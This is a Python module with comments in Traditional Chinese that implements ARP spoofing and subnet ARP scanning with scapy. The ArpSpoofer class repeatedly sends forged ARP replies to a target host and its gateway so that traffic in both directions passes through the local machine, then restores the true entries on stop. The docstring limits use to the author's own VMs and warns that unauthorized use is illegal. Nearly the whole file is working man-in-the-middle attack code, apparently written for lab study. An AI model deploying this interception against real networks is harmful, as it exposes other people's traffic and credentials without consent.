"""ARP 偽造與掃描：讓 target 和 gateway 互把對方的流量交給本機，停止時恢復。

只能在自有 VM 進行實驗。對未授權網路使用在多數地方是違法的。
"""
import threading
import time
from ipaddress import IPv4Network

from scapy.all import ARP, Ether, conf, getmacbyip, srp

from arp.packets import send_fake_reply, send_true_reply

SPOOF_INTERVAL = 2.0
RESTORE_ROUNDS = 3
RESTORE_GAP = 0.3
SCAN_TIMEOUT = 2
BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"


class ArpSpoofer:
    def __init__(self, target: str, gateway: str) -> None:
        self.target = target
        self.gateway = gateway
        self.target_mac = getmacbyip(target)
        self.gateway_mac = getmacbyip(gateway)

        # 有多張網卡時，scapy 預設網卡不一定通往 target，改用路由表選出的那張
        self.iface = conf.route.route(target)[0]

        if not self.target_mac or not self.gateway_mac:
            raise ValueError(f"拿不到 {target} 或 {gateway} 的 MAC，請確認 IP 正確、裝置上線")

        self._stop = threading.Event()

    def run(self, interval: float = SPOOF_INTERVAL) -> None:
        # 偽造兩個方向：雙方都以為對方在本機
        while not self._stop.is_set():
            send_fake_reply(self.iface, self.target, self.target_mac, self.gateway)
            send_fake_reply(self.iface, self.gateway, self.gateway_mac, self.target)
            self._stop.wait(interval)

    def stop(self) -> None:
        self._stop.set()

    def restore(self) -> None:
        # 多送幾次確保蓋掉偽造紀錄
        for _ in range(RESTORE_ROUNDS):
            send_true_reply(self.iface, self.target, self.target_mac, self.gateway, self.gateway_mac)
            send_true_reply(self.iface, self.gateway, self.gateway_mac, self.target, self.target_mac)
            time.sleep(RESTORE_GAP)


def scan(network: str) -> list[tuple[str, str]]:
    targets = [str(ip) for ip in IPv4Network(network).hosts()]
    iface = conf.route.route(targets[0])[0]
    request = Ether(dst=BROADCAST_MAC) / ARP(pdst=targets)
    answered, _ = srp(request, iface=iface, timeout=SCAN_TIMEOUT, verbose=False)

    return sorted((sent.pdst, received.hwsrc) for sent, received in answered)
